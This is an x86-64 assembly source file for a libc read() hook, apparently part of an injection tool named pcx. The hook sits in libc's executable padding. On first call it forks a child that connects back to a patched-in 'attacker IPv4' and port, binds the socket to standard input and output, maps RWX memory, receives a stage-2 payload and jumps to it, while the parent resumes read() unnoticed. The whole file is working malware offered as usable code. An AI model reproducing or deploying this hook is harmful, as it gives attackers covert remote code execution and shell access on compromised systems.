/*
 * hook.S -- position-independent read() prologue hook for pcx
 *
 * Placed in the executable padding ("text cave") at the tail of libc's
 * RX PT_LOAD.  Invoked from a 5-byte E9 jump written over read()'s
 * prologue.  Fields marked with 32/16-bit sentinel constants are patched
 * by pcx.c at install time:
 *
 *   0xA1B2C3D4  disp32 -> libc RW-segment slack (per-process gate dword)
 *   0xB1C2D3E4  disp32 -> same gate dword (store 1)
 *   0xC1D2E3F4  disp32 -> __libc_single_threaded (cmpb prologue emulation)
 *   0xD1E2F3A4  disp32 -> read()+N (resume original code)
 *   0x12345678  dword  -> attacker IPv4 in network byte order (as LE imm)
 *   0xA55A      word   -> attacker TCP port in network byte order
 *
 * Behaviour (child):
 *   connect back, dup2 the socket onto 0/1/2, mmap RWX, read the stage-2
 *   blob from the socket and jump to it.  The child never execs a libc
 *   program, so the read() hook cannot re-trigger inside it (no fork chain).
 *   gate == 0  -> set gate, fork(); child connects back and execs /bin/sh;
 *                 parent restores registers and emulates the displaced
 *                 read() prologue, then jumps to read()+N.
 *   gate != 0  -> emulate prologue, jump to read()+N.
 */
.intel_syntax noprefix
.text
.global _start
_start:
    /* cmp dword ptr [rip + gate], GEN  (GEN is patched per injection so
       re-injection re-triggers processes that tripped an older hook) */
    .byte 0x81, 0x3d
    .long 0xA1B2C3D4
    .long 0x13579BDF
    je fast_path

    /* mov dword ptr [rip + gate], GEN */
    .byte 0xc7, 0x05
    .long 0xB1C2D3E4
    .long 0x13579BDF

    /* save caller registers used by read()'s continuation and scratch */
    push rdi
    push rsi
    push rdx
    push rcx
    push r8
    push r9
    push r10
    push r11
    push rax

    /* fork() */
    mov eax, 57
    syscall
    test eax, eax
    jz child

    pop rax
    pop r11
    pop r10
    pop r9
    pop r8
    pop rcx
    pop rdx
    pop rsi
    pop rdi
    jmp fast_path

child:
    add rsp, 72                 /* drop saved-register frame */

    /* socket(AF_INET, SOCK_STREAM, 0) */
    mov eax, 41
    mov edi, 2
    mov esi, 1
    xor edx, edx
    syscall
    test eax, eax
    js exit_child
    mov r12d, eax

    /* alarm(3): bound a blocking connect() */
    mov eax, 37
    mov edi, 3
    syscall

    /* connect(fd, {AF_INET, port, ip}, 16) */
    sub rsp, 16
    mov word ptr [rsp], 2
    mov word ptr [rsp + 2], 0xA55A
    mov dword ptr [rsp + 4], 0x12345678
    mov qword ptr [rsp + 8], 0
    mov eax, 42
    mov edi, r12d
    mov rsi, rsp
    mov edx, 16
    syscall
    add rsp, 16
    test eax, eax
    jnz exit_child

    /* alarm(0): cancel the connect timeout now that we are connected */
    mov eax, 37
    xor edi, edi
    syscall

    /* dup2(fd, 0/1/2) */
    mov eax, 33
    mov edi, r12d
    xor esi, esi
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 1
    syscall
    mov eax, 33
    mov edi, r12d
    mov esi, 2
    syscall

    /* close_range(3, ~0, 0) */
    mov eax, 436
    mov edi, 3
    mov esi, 0xffffffff
    xor edx, edx
    syscall

    /* mmap(NULL, 0x4000, RWX, PRIVATE|ANONYMOUS, -1, 0) */
    xor edi, edi
    mov esi, 0x4000
    mov edx, 7
    mov r10d, 0x22
    or r8, -1
    xor r9d, r9d
    mov eax, 9
    syscall
    test rax, rax
    js exit_child
    mov rbx, rax                /* base */

    /* frame: <u32 len><blob>; read exactly len bytes */
    sub rsp, 16
    xor r12d, r12d              /* got */
.len_loop:
    lea rsi, [rsp + r12]
    mov edx, 4
    sub edx, r12d
    xor eax, eax
    xor edi, edi
    syscall
    test eax, eax
    jle exit_child
    add r12d, eax
    cmp r12d, 4
    jb .len_loop
    mov r13d, dword ptr [rsp]   /* len */
    cmp r13d, 0x4000
    ja exit_child
    xor r12d, r12d
.blob_loop:
    lea rsi, [rbx + r12]
    mov edx, r13d
    sub edx, r12d
    xor eax, eax
    xor edi, edi
    syscall
    test eax, eax
    jle exit_child
    add r12d, eax
    cmp r12d, r13d
    jb .blob_loop
    add rsp, 16

    /* hand control to the stage-2 blob; stack laid out as after a call */
    and rsp, -16
    sub rsp, 8
    jmp rbx

exit_child:
    mov eax, 231                /* exit_group(0) */
    xor edi, edi
    syscall

fast_path:
    /* 20-byte prologue emulation slot (builder fills per prologue kind) */
    .byte 0x80, 0x3d
    .long 0xC1D2E3F4
    .byte 0x00
    .fill 33, 1, 0x90
    .byte 0xE9
    .long 0xD1E2F3A4

